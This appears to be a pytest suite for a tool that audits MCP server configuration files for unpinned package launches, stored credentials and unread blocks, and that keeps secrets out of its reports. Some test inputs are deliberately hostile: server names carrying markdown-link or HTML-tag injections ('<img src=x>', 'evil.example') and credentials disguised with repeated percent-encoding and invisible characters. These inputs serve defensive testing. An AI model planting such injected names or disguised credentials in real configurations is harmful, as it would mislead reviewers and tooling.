    assert code == 0 and sorted((r["id"], r["disabled"]) for r in found["rows"]) == [("o", True), ("z", True)]
    assert [f["class"] for f in found["findings"]] == ["REMOTE_NO_TLS"] and found["unread_blocks"] == []


@pytest.mark.parametrize("unread, count", [
    ({"agents": {CANARY: {"command": "npx", "args": ["p@latest"], "env": {"API_KEY": CANARY}}}}, 1),
    ({"a": [{"b": [{"/home" + "/x/secret": {"url": "https://a.example.test/m"}}]}]}, 1),
    ({"x": {"type": "stdio", "command": ["npx", "p"]}, "y": {"type": "streamable-http", "serverUrl": "https://a.example.test"}, "z": {"httpUrl": "u"}}, 3),
    ({"mcp": {"crm": {"command": ["npx", "-y", "crm-mcp"]}}}, 1),
    ({"mcp": {"type": "local", "command": ["npx", "p"]}}, 1),
    ({"mcp": [{"command": "npx"}]}, 2),  # the block of a wrong type, and the object in it
    ({"mcp": "npx crm-mcp"}, 1),
    ({"profiles": {"work": {"context_servers": {"z": {"command": {"path": "npx"}}}}}}, 1),
    ({"command": {"build": {"template": "x"}}}, 1),  # opencode's own commands: told, because the key could start a server
    ({"properties": {"url": {"type": "string"}}}, 1),
])
def test_a_block_that_looks_like_a_server_and_is_not_read_makes_the_run_incomplete(tmp_path, unread, count):
    for extra in ((), ("--fail-on", "low")):
        code, outs, errs = report(tmp_path, BAD, unread, extra=extra)
        assert code == 5
        document = json.loads(outs["json"])
        assert document["unread_blocks"] == [{"source": "f1.json", "position": f"block[{n}]"} for n in range(1, count + 1)]
        assert document["result"] == "INCOMPLETE" and document["counts"]["unread_blocks"] == count
        assert "## Not read" in outs["markdown"] and "- result: INCOMPLETE" in outs["markdown"] and "`f1.json` `block[1]`" in outs["markdown"]
        sarif = json.loads(outs["sarif"])["runs"][0]
        assert sarif["properties"]["result"] == "INCOMPLETE" and sarif["properties"]["unread_blocks"] == count
        assert [r["level"] for r in sarif["results"] if r["ruleId"] == "NOT_READ"] == ["warning"] * count
        assert "NOT_READ" in {rule["id"] for rule in sarif["tool"]["driver"]["rules"]}
        assert set(errs.values()) == {f"AUDIT_INCOMPLETE NOT_READ blocks={count}\n"}
        assert all(CANARY not in text and "/x/secret" not in text for text in [*outs.values(), *errs.values()])


@pytest.mark.parametrize("beside", [
    {"hooks": [{"type": "command", "command": "./x.sh"}]}, {"repository": {"type": "git", "url": "https://a.example.test/r.git"}},
    {"tasks": [{"type": "shell", "command": "npm test"}]}, {"url": ""}, {"url": None},
    {"inputs": [{"type": "promptString", "id": "k", "password": True}]},
    {"openapi": "3", "servers": [{"url": "https://a.example.test"}]}, {"projects": {"/x": {"history": [{"display": "npx"}]}}},
])
def test_an_ordinary_block_is_not_taken_for_a_server(tmp_path, beside):
    code, outs, errs = report(tmp_path, {**GOOD, **beside})
    assert code == 0 and json.loads(outs["json"])["unread_blocks"] == [] and set(errs.values()) == {""}
    assert "## Not read" not in outs["markdown"]


def test_a_stored_password_of_an_unread_block_is_withheld_from_names(tmp_path):
    hidden = {"agents": {"a": {"command": "x", "env": {"API_KEY": CANARY}}}}
    code, outs, _errs = report(tmp_path, {"mcpServers": {CANARY: {"command": "x"}}, **hidden})
    assert code == 5 and all(CANARY not in text for text in outs.values())


def test_two_sources_of_one_environment_are_both_read():
    entry = {"command": "x", "env": {"A_TOKEN": FIRST}, "environment": {"B_TOKEN": SECOND}}
    assert [f["key"] for f in audit(entry)[1]] == ["A_TOKEN", "B_TOKEN"]


@pytest.mark.parametrize("extra, count", [
    ({}, 0), ({"type": "stdio", "disabled": True, "enabled": True, "inheritEnv": False, "envFile": "x"}, 0),
    ({"cwd": "/srv", "oauth": {"clientSecret": CANARY}, CANARY: 1}, 3), ({"type": CANARY}, 1), ({"disabled": "yes"}, 1),
    ({"inheritEnv": "true"}, 1),
])
def test_fields_of_an_entry_that_are_not_read_are_counted(tmp_path, extra, count):
    code, outs, _errs = report(tmp_path, {"mcpServers": {"a": {"command": "x", **extra}}})
    document = json.loads(outs["json"])
    assert code == 0 and document["rows"][0]["unread_fields"] == document["counts"]["unread_fields"] == count
    assert (f"- fields of server entries that are not read: {count}" in outs["markdown"]) is bool(count)
    assert json.loads(outs["sarif"])["runs"][0]["properties"]["unread_fields"] == count
    assert all(CANARY not in text for text in outs.values())


@pytest.mark.parametrize("entry, count", [
    ({"url": "https://a.example.test", "args": ["--token", CANARY]}, 1), ({"command": "  ", "args": ["p"]}, 1),
    ({"command": {"path": "x", "args": ["a"], "other": 1}, "args": ["b"]}, 2),
])
def test_arguments_without_a_command_are_counted_as_not_read(entry, count):
    assert mcp.inspect_server("c.json", "a", entry)[0]["unread_fields"] == count


@pytest.mark.parametrize("documents", [
    [{}], [{"mcpServers": {}}], [{}, {"unrelated": True}], [[]], [{"context_servers": {}}],
])
def test_nothing_to_audit_is_refused(tmp_path, documents):
    code, outs, errs = report(tmp_path, *documents)
    assert code == 3 and set(outs.values()) == {""} and set(errs.values()) == {"AUDIT_REFUSED NOTHING_TO_AUDIT\n"}


def test_a_declaration_alone_is_something_to_audit(tmp_path):
    path = str(write(tmp_path, "d.json", {"name": "n", "tier": "read", "rotated_at": "2026-01-01"}))
    code, out, _err = run(["--declarations", path, "--mcp", str(write(tmp_path, "c.json", {}))])
    assert code == 0 and json.loads(out)["result"] == "CLEAN"


def test_a_file_without_servers_is_named_in_every_format(tmp_path):
    code, outs, _errs = report(tmp_path, GOOD, {}, {"mcpServers": {}})
    document = json.loads(outs["json"])
    assert code == 0 and document["files_not_audited"] == ["f1.json", "f2.json"] and document["result"] == "CLEAN"
    assert "Not audited: 2 file(s) without a known server block: `f1.json`, `f2.json`." in outs["markdown"]
    properties = json.loads(outs["sarif"])["runs"][0]["properties"]
    assert properties["files_not_audited"] == ["f1.json", "f2.json"] and properties["files_without_servers"] == 2
    assert "Not audited" not in report(tmp_path, GOOD)[1]["markdown"]


@pytest.mark.parametrize("password", ["hunter2" + "file"])
def test_the_name_of_a_file_without_servers_is_withheld_when_it_is_a_password(tmp_path, password):
    config = str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x", "env": {"API_KEY": password}}}}))
    other = str(write(tmp_path, f"{password}.json", {}))
    for form in ("json", "markdown", "sarif"):
        code, out, _err = run(["--mcp", config, "--mcp", other, "--format", form])
        assert code == 0 and password not in out and "NAME_WITHHELD" in out


def test_entries_of_a_folder_that_are_not_read_are_counted(tmp_path):
    write(tmp_path, "a.json", GOOD)
    (tmp_path / "notes.txt").write_text("x", encoding="utf-8")
    (tmp_path / "b.JSON").write_text("x", encoding="utf-8")
    (tmp_path / "sub").mkdir()
    for form, expected in (("json", '"folder_entries_ignored": 3'), ("markdown", "Not opened in the folders given: 3 "), ("sarif", '"folder_entries_ignored": 3')):
        code, out, _err = run(["--mcp", str(tmp_path), "--format", form])
        assert code == 0 and expected in out and "notes.txt" not in out
    assert "Not opened" not in run(["--mcp", str(tmp_path / "a.json"), "--format", "markdown"])[1]


@pytest.mark.parametrize("document, result", [(GOOD, "CLEAN"), (BAD, "FINDINGS"), ({**BAD, "x": {"command": "y"}}, "INCOMPLETE")])
def test_the_result_has_a_name_in_every_format(tmp_path, document, result):
    for extra in ((), ("--fail-on", "high")):
        code, outs, _errs = report(tmp_path, document, extra=extra)
        assert code == (5 if result == "INCOMPLETE" else 0)
        assert json.loads(outs["json"])["result"] == json.loads(outs["sarif"])["runs"][0]["properties"]["result"] == result
        assert f"- result: {result}\n" in outs["markdown"]


@pytest.mark.parametrize("seed", range(2))
def test_no_input_value_leaks_from_the_new_shapes(tmp_path, seed):
    import random

    rnd = random.Random(seed)

    def entry():
        made = random_entry(rnd)
        if not isinstance(made, dict):
            return made
        if rnd.random() < 0.3:
            made["command"] = {"path": rnd.choice(["npx", random_value(rnd)]), "args": made.get("args"), "env": made.get("env"), MARK: MARK}
        if rnd.random() < 0.3:
            made["environment"] = made.pop("env", None)
        if rnd.random() < 0.3:
            made["type"] = rnd.choice(["local", "remote", "stdio", random_value(rnd)])
        if rnd.random() < 0.3:
            made["oauth"] = {"clientSecret": random_value(rnd)}
        return made

    documents = [{"context_servers": {f"z{n}": entry() for n in range(600)}, "mcp": {f"o{n}": entry() for n in range(600)},
                  MARK: {f"/{MARK}/{n}": entry() for n in range(600)}} for _ in range(2)]
    args = ["--mcp", str(write(tmp_path, "a.json", documents[0])), "--mcp", str(write(tmp_path, "b.json", documents[1]))]
    for form in ("json", "markdown", "sarif"):
        code, out, err = run([*args, "--format", form, "--top", "5000"])
        assert code == 5 and MARK not in (out + err).lower()


@pytest.mark.parametrize("vendor", sorted(VENDOR_TOKENS))
@pytest.mark.parametrize("place", ["args", "env", "name"])
def test_a_vendor_token_is_high_and_never_printed(tmp_path, vendor, place):
    token = VENDOR_TOKENS[vendor]
    entry = {"command": "node", "args": ["s.js", token] if place == "args" else ["s.js"], "env": {"SETTING": token} if place == "env" else {}}
    path = tmp_path / "c.json"
    path.write_text(json.dumps({"mcpServers": {token if place == "name" else "one": entry}}), encoding="utf-8")
    for form in ("json", "markdown", "sarif"):
        code, out, err = run(["--mcp", str(path), "--format", form])
        assert token not in out + err
        assert (code, "SECRET_SHAPED_LITERAL" in out) == ((4, False) if place == "name" else (0, True))


@pytest.mark.parametrize("text", ["pypi-mirror-server", "SG.eu-west.region", "shpat_example", "hvs.region", "20:AA", "glpat-NAME", "dop_v1_token"])
def test_a_word_with_a_vendor_prefix_is_no_token(text):
    assert secrets.shape_class(text) is None


@pytest.mark.parametrize("name", ["https://evil.example", "<https://evil.example>", "[x](https://evil.example)", "WWW.evil.example", "<img src=x>"])
def test_a_name_is_never_a_link_or_a_tag(tmp_path, name):
    file = name.replace("https://", "www.").replace("/", "") + ".json"
    write(tmp_path, file, {"mcpServers": {name: {"command": "npx", "args": ["p"]}}})
    _, out, _ = run(["--mcp", str(tmp_path / file), "--format", "markdown"])
    bare = re.sub(r"`[^`]*`", "", out)
    assert f"`{name}`" in out and not re.search(r"(?i)evil|www|<|\]\(", bare)
    _, out, _ = run(["--mcp", str(tmp_path / file), "--format", "sarif"])
    result = json.loads(out)["runs"][0]["results"][0]
    assert result["properties"]["id"] == name and not re.search(r"(?i)://|www\.|[<>\[\]]", result["message"]["text"])


@pytest.mark.parametrize("document", [{"agents": {"x": {"command": "npx", "args": ["p"]}}}, {"command": "npx", "args": ["p"]}])
def test_a_server_only_in_an_unknown_place_is_incomplete_not_nothing(tmp_path, document):
    path = write(tmp_path, "c.json", document)
    for form in ("json", "markdown", "sarif"):
        code, out, err = run(["--mcp", str(path), "--format", form])
        assert code == 5 and "INCOMPLETE" in out and "block[1]" in out and err == "AUDIT_INCOMPLETE NOT_READ blocks=1\n"


# --- Seal 62: every object that could start a server is read, named or refused ---
SPELLINGS = ["command", "Command", "COMMAND", "url", "URL", "Url", "serverUrl", "serverurl", "SERVERURL", "httpUrl", "HttpURL"]
VALUES = ["npx", "https://a.example.test/m", ["npx", "p"], ["docker", "run", "-p", 8080, "img"], ["npx", None], ["npx", True], ["npx", {"a": 1}],
          ["npx", ["b"]], True, False, 0, 8080, 1.5, {"program": "npx"}, {"path": "npx"}, {"href": "x"}, ["https://a.example.test"]]
EMPTY = [None, "", "  ", [], {}]
OTHER_THINGS = ["command", "prompt", "agent", "git", "svn", "hg", "vcs", "shell", "process"]
TRANSPORTS = [None, "stdio", "local", "remote", "http", "sse", "streamable-http", "ws", "custom", "", 5]


def _server_like(rnd):
    key, value = rnd.choice(SPELLINGS), rnd.choice(VALUES + EMPTY if rnd.random() < 0.3 else VALUES)
    node = {key: value}
    kind = rnd.choice(OTHER_THINGS) if rnd.random() < 0.1 else rnd.choice(TRANSPORTS)
    if kind is not None:
        node["type"] = kind
    return node, key, value, kind


def _bury(rnd, node):
    """``node`` somewhere below a few keys and lists that mean nothing."""
    for _ in range(rnd.randint(0, 5)):
        node = rnd.choice([{"x": node}, {"y": 1, "z": node}, [node], ["a", None, node], {"env": node, "n": 1} if False else {"w": [node]}])
    return node


def _understood(key, value):
    """What the tool can read of a server in a known place, written down here on its own."""
    if key == "command":
        if isinstance(value, dict):
            return isinstance(value.get("path"), str)
        if isinstance(value, list):
            return all(isinstance(item, (str, int, float)) and not isinstance(item, bool) for item in value)
        return isinstance(value, str)
    return key in ("url", "serverUrl", "httpUrl") and isinstance(value, str)


def _place(rnd, node):
    """``(document, whether the node stands where a server is read, name it then has)``. A good server stands beside it."""
    good = {"command": "node", "args": ["s.js"]}
    where = rnd.choice(["anywhere", "anywhere", "anywhere", "top", "mcpServers", "servers", "context_servers", "mcp.servers", "project", "opencode",
                        "field", "args", "command", "env value", "env item", "headers value", "mcp itself", "mcpServers itself", "beside the servers", "list item"])
    if where in ("mcpServers", "servers", "context_servers"):
        return {where: {"cand": node}, "other": 1} if where == "mcpServers" else {"mcpServers": {"ok": good}, where: {"cand": node}}, True, "cand"
    if where == "mcp.servers":
        return {"mcpServers": {"ok": good}, "mcp": {"servers": {"cand": node}}}, True, "cand"
    if where == "project":
        return {"mcpServers": {"ok": good}, "projects": {"/p": {"mcpServers": {"cand": node}}}}, True, "cand"
    if where == "opencode":
        return {"mcpServers": {"ok": good}, "mcp": {"cand": node}}, node.get("type") in ("local", "remote"), "cand"
    inside = {"field": {"command": "node", "extra": _bury(rnd, node)}, "args": {"command": "node", "args": ["a", _bury(rnd, node)]},
              "command": {"command": ["node", _bury(rnd, node)]}, "env value": {"command": "node", "env": {"A": _bury(rnd, node)}},
              "env item": {"command": "node", "env": [{"name": "A", "value": "1", "more": _bury(rnd, node)}]},
              "headers value": {"command": "node", "headers": {"A": _bury(rnd, node)}}}
    if where in inside:
        return {"mcpServers": {"ok": inside[where]}}, False, None
    if where == "mcp itself":
        return {"mcpServers": {"ok": good}, "mcp": dict(node)}, False, None
    if where == "mcpServers itself":
        return {"mcpServers": {"ok": good, **node}}, False, None
    if where == "beside the servers":
        return {**node, "mcpServers": {"ok": good}}, False, None
    if where == "list item":
        return {"mcpServers": {"ok": good}, "list": [1, "a", node]}, False, None
    if where == "top":
        return {"mcpServers": {"ok": good}, "k": node}, False, None
    return {"mcpServers": {"ok": good}, "deep": _bury(rnd, node)}, False, None


@pytest.mark.parametrize("seed", range(3))
def test_no_object_that_could_start_a_server_passes_in_silence(tmp_path, seed):
    import random

    rnd = random.Random(seed)
    path = tmp_path / "c.json"
    for case in range(1500):
        node, key, value, kind = _server_like(rnd)
        document, known, name = _place(rnd, node)
        # a list item inside the start command that is no text makes the entry itself unreadable
        broken = not known and name is None and isinstance(document.get("mcpServers", {}).get("ok", {}).get("command"), list)
        path.write_text(json.dumps(document), encoding="utf-8")
        code, out, _err = run(["--mcp", str(path), "--today", TODAY])
        if code == 3:
            continue  # refused: no report, so nothing is passed
        report = json.loads(out)
        where = json.dumps(document)
        empty = value in EMPTY and not isinstance(value, (bool, int, float))
        if known:
            assert name in [row["id"] for row in report["rows"]], where
            expected = 0 if empty or _understood(key, value) else 1
        elif name is None and "mcpServers" in document and document["mcpServers"].get(key) is value and isinstance(value, dict):
            assert key in [row["id"] for row in report["rows"]], where  # the block's own key is then a server name
            continue
        elif "mcp" in document and document["mcp"] == node:
            expected = 0 if empty or kind in OTHER_THINGS else 1
        else:
            expected = 0 if empty or kind in OTHER_THINGS else 1
        expected = max(expected, int(broken))
        assert report["counts"]["unread_blocks"] >= expected, where
        assert not expected or (code == 5 and report["result"] == "INCOMPLETE"), where
        assert expected or report["counts"]["unread_blocks"] == 0, where


@pytest.mark.parametrize("document", [
    {"openapi": "3.1.0", "servers": [{"url": "https://a.example.test", "description": "d"}], "info": {"license": {"name": "x", "url": "https://a.example.test/l"}}},
    {"swagger": "2.0", "externalDocs": {"url": "https://a.example.test"}},
    {"repository": {"type": "git", "url": "https://a.example.test/r.git"}},
    {"hooks": [{"type": "command", "command": "./x.sh"}], "statusLine": {"type": "command", "command": "s"}},
    {"tasks": [{"type": "shell", "command": "npm test"}, {"type": "process", "command": "make"}]},
])
def test_a_file_that_means_something_else_is_no_false_alarm(tmp_path, document):
    path = write(tmp_path, "c.json", {**document, "mcpServers": {"ok": {"command": "node"}}})
    code, out, _err = run(["--mcp", str(path)])
    assert code == 0 and json.loads(out)["result"] == "CLEAN"


@pytest.mark.parametrize("document", [
    {"openapi": "3", "x": {"command": "npx"}}, {"openapi": "3", "x": {"httpUrl": "https://a.example.test"}},
    {"openapi": "3", "servers": {"a": {"url": "http://a.example.test"}}},
])
def test_an_api_description_hides_no_server(tmp_path, document):
    path = write(tmp_path, "c.json", {**document, "mcpServers": {"ok": {"command": "node"}}})
    _code, out, _err = run(["--mcp", str(path)])
    assert json.loads(out)["result"] != "CLEAN"


@pytest.mark.parametrize("entry, location", [
    ({"command": "node", "args": ["a", {"token": "x"}]}, "args"), ({"command": "node", "args": [None]}, "args"), ({"command": "node", "args": [["a"]]}, "args"),
    ({"command": ["node", True]}, "command"), ({"command": {"path": "node", "args": [{"a": 1}]}}, "args"),
    ({"command": "node", "env": [{"name": "A", "value": "1", "more": {"a": 1}}]}, "env"), ({"command": "node", "headers": [["a"]]}, "headers"),
])
def test_an_item_that_is_no_text_or_number_is_told_and_never_made_text(entry, location):
    findings = audit(entry)[1]
    assert [(f["class"], f["location"]) for f in findings] == [("MALFORMED_ENTRY", location)]


def test_numbers_in_a_list_are_read_and_a_junk_word_hides_no_package():
    assert audit({"command": "node", "args": ["--port", 8080]})[1] == []
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(audit({"command": "npx", "args": [None, "pkg@latest"]})[1])
    assert [f["class"] for f in audit({"command": "npx", "args": [None, "pkg@1.2.3"]})[1]] == ["MALFORMED_ENTRY"]


# M4, M5, M12: a stored credential typed again as a name, in any spelling
STORED = ["ab-12", "q7_x", "zq.wx", "k9x2", "correct-horse-battery", "Winter2026-garden"]


def _stored(value):
    address = "https://u:" + value + "@h.example.test/"
    return [{"env": {"DB_PASSWORD": value}}, {"env": {"CONNECTION": "Server=db;User=a;Password=" + value + ";Timeout=3"}},
            {"env": {"CONNECTION": "Server=db;Pwd=" + value}}, {"env": [{"name": "API_KEY", "value": value}]}, {"args": ["--password", value]},
            {"args": ["--token=" + value]}, {"args": ["Server=db;Password=" + value]}, {"args": ["Password=" + value + ";Server=db"]},
            {"env": {"DB": address}}, {"url": address}, {"env": {"DB": "postgresql://h.example.test/db?password=" + value}},
            {"args": ["postgresql://h.example.test/db?sslmode=on&password=" + value]}, {"env": {"C": json.dumps({"apiKey": value})}},
            {"headers": {"Authorization": "Bearer " + value}}, {"env": {"API_KEY": "${X:-" + value + "}"}}, {"Env": {"API_KEY": value}}]


def _typed_again(rnd, value):
    def percent(text):
        return "".join(f"%{byte:02X}" for byte in text.encode())

    spelled = rnd.choice([value, value.upper(), percent(value), percent(percent(value)), percent(percent(percent(value))),
                          value.replace("-", "%252D").replace("_", "%255F")])
    for _ in range(rnd.randint(0, 3)):
        at = rnd.randint(0, len(spelled))
        if not spelled.startswith("%"):
            spelled = spelled[:at] + rnd.choice(["\u200b", "\ufe0f", "\u034f", "\u00ad", "\x01", "\x7f", "\U000e0100", "\u180b", "\u2060"]) + spelled[at:]
    return rnd.choice(["", "srv-", "a."]) + spelled


@pytest.mark.parametrize("seed", range(2))
def test_a_stored_credential_is_withheld_from_names_in_every_spelling(tmp_path, seed):
    import random

    rnd = random.Random(seed)
    for value in STORED:
        for number, entry in enumerate(_stored(value)):
            name = _typed_again(rnd, value)
            holder = {"command": "node", **entry}
            document = {"mcpServers": {name: {"command": "node"}, "holder": holder}}
            if "Env" in entry:  # a block in an unknown place: its credentials count as well
                document = {"mcpServers": {name: {"command": "node"}}, "other": {"command": "x", "Env": entry["Env"]}}
            path = write(tmp_path, "c.json", document)
            _code, out, _err = run(["--mcp", str(path), "--today", TODAY])
            ids = sorted(row["id"] for row in json.loads(out)["rows"])
            assert "NAME_WITHHELD" in ids, (value, number, ascii(name))
    for value in STORED:
        name = _typed_again(rnd, value).replace("/", "")
        config = write(tmp_path, "h.json", {"mcpServers": {"a": {"command": "node", "env": {"API_KEY": value}}}})
        other = write(tmp_path, f"{name}.json", {"mcpServers": {"b": {"command": "node"}}})
        _code, out, _err = run(["--mcp", str(config), "--mcp", str(other), "--today", TODAY])
        assert "NAME_WITHHELD" in [row["source"] for row in json.loads(out)["rows"]], ascii(name)


def test_a_connection_string_password_is_a_finding_and_a_reference_there_is_not():
    for entry in ({"env": {"C": "Server=db;Pass" "word=hunter2secret"}}, {"args": ["--cs=Server=db;Pwd=hunter2secret"]}):
        assert NAMED in found_in({"command": "x", **entry})[0]
    for value in ("Server=db;Password=${P}", "Server=db;Mode=a", "a=1;b=2"):
        assert found_in({"command": "x", "env": {"C": value}}) == (set(), set())


# M6
def test_the_query_of_an_address_of_any_scheme_is_read():
    for entry in ({"env": {"D": "postgresql://h.example.test/db?password=hunter2secret"}}, {"args": ["redis://h.example.test/?token=hunter2secret"]}):
        assert NAMED in found_in({"command": "x", **entry})[0]
    assert found_in({"command": "x", "env": {"D": "postgresql://h.example.test/db?sslmode=require&password=${P}"}}) == (set(), set())


# M7, M9
def test_no_two_files_or_blocks_of_a_report_share_a_label(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    for folder, name in (("a", "mcp.json"), ("b", "mcp.json"), ("c", "mcp.json#2")):
        Path(folder).mkdir()
        write(Path(folder), name, {"mcpServers": {folder: {"command": "npx", "args": ["p"]}}})
    for order in (("a", "b", "c"), ("c", "a", "b")):
        typed = [arg for folder in order for arg in ("--mcp", f"{folder}/mcp.json" + ("#2" if folder == "c" else ""))]
        results = _sarif_results(typed)["runs"][0]["results"]
        places = {(r["properties"]["id"], r["properties"]["sourceLabel"], r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]) for r in results}
        assert len({label for _, label, _ in places}) == 3
        assert {(name, uri) for name, _, uri in places} == {("a", "a/mcp.json"), ("b", "b/mcp.json"), ("c", "c/mcp.json%232")}


def test_one_name_in_two_blocks_of_a_file_is_two_labels(tmp_path):
    server = {"type": "local", "command": ["npx", "p"]}
    path = write(tmp_path, "c.json", {"mcp": {"servers": {"srv": server}, "srv": server}, "servers": {"srv": server}})
    results = _sarif_results(["--mcp", str(path)])["runs"][0]["results"]
    assert len({r["properties"]["sourceLabel"] for r in results}) == 3
    assert {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in results} == {"c.json"}


# M10
@pytest.mark.parametrize("shell, script", [
    ("cmd", "C:\\Program Files\\nodejs\\npx.cmd -y pkg@latest"), ("cmd.exe", "C:\\Program Files (x86)\\nodejs\\npx.cmd -y pkg@latest"),
    ("cmd", "echo x && C:\\Program Files\\nodejs\\npx.cmd -y pkg@latest"), ("powershell", "C:\\Program Files\\nodejs\\npx.cmd -y pkg@latest"),
    ("bash", "C:\\Program Files\\nodejs\\npx.cmd -y pkg@latest"),
])
def test_an_unquoted_windows_program_path_in_a_script_is_one_program(shell, script):
    flag = "-c" if shell == "bash" else "/c"
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(audit({"command": shell, "args": [flag, script]})[1])
    assert audit({"command": shell, "args": [flag, script.replace("@latest", "@1.2.3")]})[1][0]["class"] == "SHELL_WRAPPED"


def test_a_junk_item_behind_a_secret_option_is_only_told_as_junk():
    assert [f["class"] for f in audit({"command": "x", "args": ["--token", {"a": 1}]})[1]] == ["MALFORMED_ENTRY"]


def test_very_many_duplicate_names_and_unread_blocks_are_read_quickly(tmp_path):
    import time

    block = {f"s{n}": 1 for n in range(35000)}
    path = write(tmp_path, "c.json", {"mcpServers": block, "servers": block, "other": [{"command": "x"}] * 5000, "deep": ";C:\\" * 30000})
    start = time.process_time()
    assert run(["--mcp", str(path)])[0] == 5 and time.process_time() - start < 30


@pytest.mark.parametrize("document", [
    {"mcpServers": {"url": {"command": "node"}, "command": {"command": "node"}}},
    {"mcpServers": {"a": {"command": "node", "env": {"URL": "https://a.example.test", "COMMAND": "x"}, "headers": {"Url": "x"}}}},
    {"mcpServers": {"a": {"command": {"path": "node", "env": {"URL": "x"}}}}},
])
def test_a_server_named_url_and_a_variable_named_url_are_no_false_alarm(tmp_path, document):
    code, out, _err = run(["--mcp", str(write(tmp_path, "c.json", document))])
    assert code == 0 and json.loads(out)["counts"]["unread_blocks"] == 0


# A server that would otherwise be read without a word
@pytest.mark.parametrize("field", ["url", "serverUrl", "httpUrl"])
def test_a_url_field_that_holds_no_address_is_malformed(tmp_path, field):
    for text in ("npx evil", "tools.example.test/mcp", "//x/y", "https://", "mailto:a", "${U:-npx evil}"):
        assert ("MALFORMED_URL", None) in classes(audit({field: text})[1]), text
    for text in ("https://a.example.test/m", "unix:///tmp/s", "${MCP_URL}", "${input:x}", "${HOST}/mcp", "$HOST/mcp", "{env:U}/mcp", "%U%/mcp", "<your-url>/mcp"):
        assert "MALFORMED_URL" not in {f["class"] for f in audit({field: text})[1]}, text
    path = write(tmp_path, "c.json", {"mcpServers": {"a": {field: "npx evil"}}})
    assert "evil" not in run(["--mcp", str(path), "--format", "markdown"])[1]


@pytest.mark.parametrize("entry", [
    {"command": "https://a.example.test/m"}, {"command": ["http://a.example.test/m", "x"]}, {"command": "A=1 https://a.example.test/m"},
])
def test_an_address_as_the_program_is_malformed(entry):
    assert [(f["class"], f["detail"]) for f in audit(entry)[1]] == [("MALFORMED_ENTRY", "address-as-command")]
    assert audit({"command": "node", "args": ["https://a.example.test/m"]})[1] == [] and audit({"command": ["node", 3]})[1] == []


def test_a_password_in_an_address_as_the_program_is_withheld_from_names(tmp_path):
    address = "https://u:" + "hunter2secret" + "@h.example.test/m"
    path = write(tmp_path, "c.json", {"mcpServers": {"hunter2secret": {"command": address}}})
    assert "hunter2secret" not in run(["--mcp", str(path)])[1]


@pytest.mark.parametrize("name, entry", [
    ("ab-12", {"env": {"DB_CREDENTIALS": "host=db password=ab-12"}}),  # a short password that only the words of the value give
    ("%6" + "%3" * 6 + "1b-12", {"env": {"DB_PASSWORD": "ab-12"}}),  # each digit is made by the decoding before it, seven times
])
def test_what_only_one_part_of_the_comparison_finds(tmp_path, name, entry):
    path = write(tmp_path, "c.json", {"mcpServers": {name: {"command": "node"}, "holder": {"command": "node", **entry}}})
    assert "NAME_WITHHELD" in [row["id"] for row in json.loads(run(["--mcp", str(path)])[1])["rows"]]


# --- Seal 64: ordinary files of the clients are no false alarm, and what stands beside the servers is named ---
STDIO = {"command": "node", "args": ["s.js"]}
CLIENT_FILES = {
    "plugin.json": ({
        "name": "deploy-tools", "author": {"name": "A", "url": "https://a.example.test"}, "repository": "https://a.example.test/r", "mcpServers": {"api": STDIO},
        "hooks": {"PostToolUse": [{"matcher": "Write", "hooks": [{"type": "command", "command": "./format.sh"}]}]},
        "lspServers": {"go": {"command": "gopls", "args": ["serve"], "extensionToLanguage": {".go": "go"}}},
        "monitors": [{"name": "m", "command": "./poll.sh", "description": "d"}]}, {"author": 1, "hooks": 1, "lspServers": 1, "monitors": 1}),
    ".claude.json": ({
        "mcpServers": {"api": STDIO}, "projects": {"/p": {"mcpServers": {"b": STDIO}}}, "statusLine": {"type": "command", "command": "jq -r .model"},
        "hooks": {"Stop": [{"hooks": [{"type": "http", "url": "https://a.example.test/hook"}, {"type": "command", "command": "./x.sh"}]}]},
        "extraKnownMarketplaces": {"m": {"source": {"source": "git", "url": "https://a.example.test/p.git"}}},
        "allowedMcpServers": [{"serverUrl": "https://*.example.test/*"}]}, {"allowedMcpServers": 1, "extraKnownMarketplaces": 1, "hooks": 2, "statusLine": 1}),
    "settings.json": ({  # VS Code, with flat keys
        "editor.tabSize": 2, "mcp.servers": {"api": STDIO}, "json.schemas": [{"fileMatch": ["/.babelrc"], "url": "https://a.example.test/babelrc"}],
        "launch": {"configurations": [{"type": "msedge", "request": "launch", "url": "http://localhost:8000"}]}}, {"json.schemas": 1, "launch": 1}),
    "mcp.json": ({"servers": {"api": STDIO}, "inputs": [{"id": "k", "type": "command", "command": "extension.pick"}]}, {"inputs": 1}),
    "zed-settings.json": ({
        "context_servers": {"api": {**STDIO, "env": {}}}, "formatter": {"external": {"command": "sed", "arguments": ["-e", "s/ *$//"]}},
        "languages": {"C": {"formatter": {"external": {"command": "clang-format"}}}}, "agent_servers": {"a": {"type": "custom", "command": "node", "env": {}}},
        "lsp": {"rust-analyzer": {"initialization_options": {"check": {"command": "clippy"}}}}}, {"agent_servers": 1, "formatter": 1, "languages": 1, "lsp": 1}),
    "opencode.json": ({
        "mcp": {"api": {"type": "local", "command": ["node", "s.js"]}}, "formatter": {"p": {"command": ["deno", "fmt", "$FILE"], "extensions": [".md"]}},
        "lsp": {"c": {"command": ["c-lsp", "--stdio"], "extensions": [".c"]}}, "command": {"test": {"template": "Run the tests"}}}, {"formatter": 1, "lsp": 1}),
    "package.json": ({
        "mcpServers": {"api": STDIO}, "bugs": {"url": "https://a.example.test/b"}, "contributors": [{"name": "B", "url": "https://b.example.test"}],
        "maintainers": [{"name": "B", "url": "https://b.example.test"}], "funding": [{"type": "individual", "url": "https://a.example.test/f"}],
        "repository": {"type": "git", "url": "git+https://a.example.test/r.git"}, "lic" "ense": {"type": "ISC", "url": "https://a.example.test/l"},
        "lic" "enses": [{"type": "MIT", "url": "https://a.example.test/m"}]},
        {"bugs": 1, "contributors": 1, "funding": 1, "license": 1, "licenses": 1, "maintainers": 1, "repository": 1}),
}


@pytest.mark.parametrize("file", CLIENT_FILES)
def test_a_real_file_of_a_client_ends_0_and_names_its_other_sections(tmp_path, file):
    document, sections = CLIENT_FILES[file]
    path = write(tmp_path, file, document)
    text = "not MCP servers, not audited: " + ", ".join(f"{name} {count}" for name, count in sections.items())
    outs = {}
    for form in ("json", "markdown", "sarif"):
        code, outs[form], err = run(["--mcp", str(path), "--format", form, "--fail-on", "low"])
        assert (code, err) == (0, "")
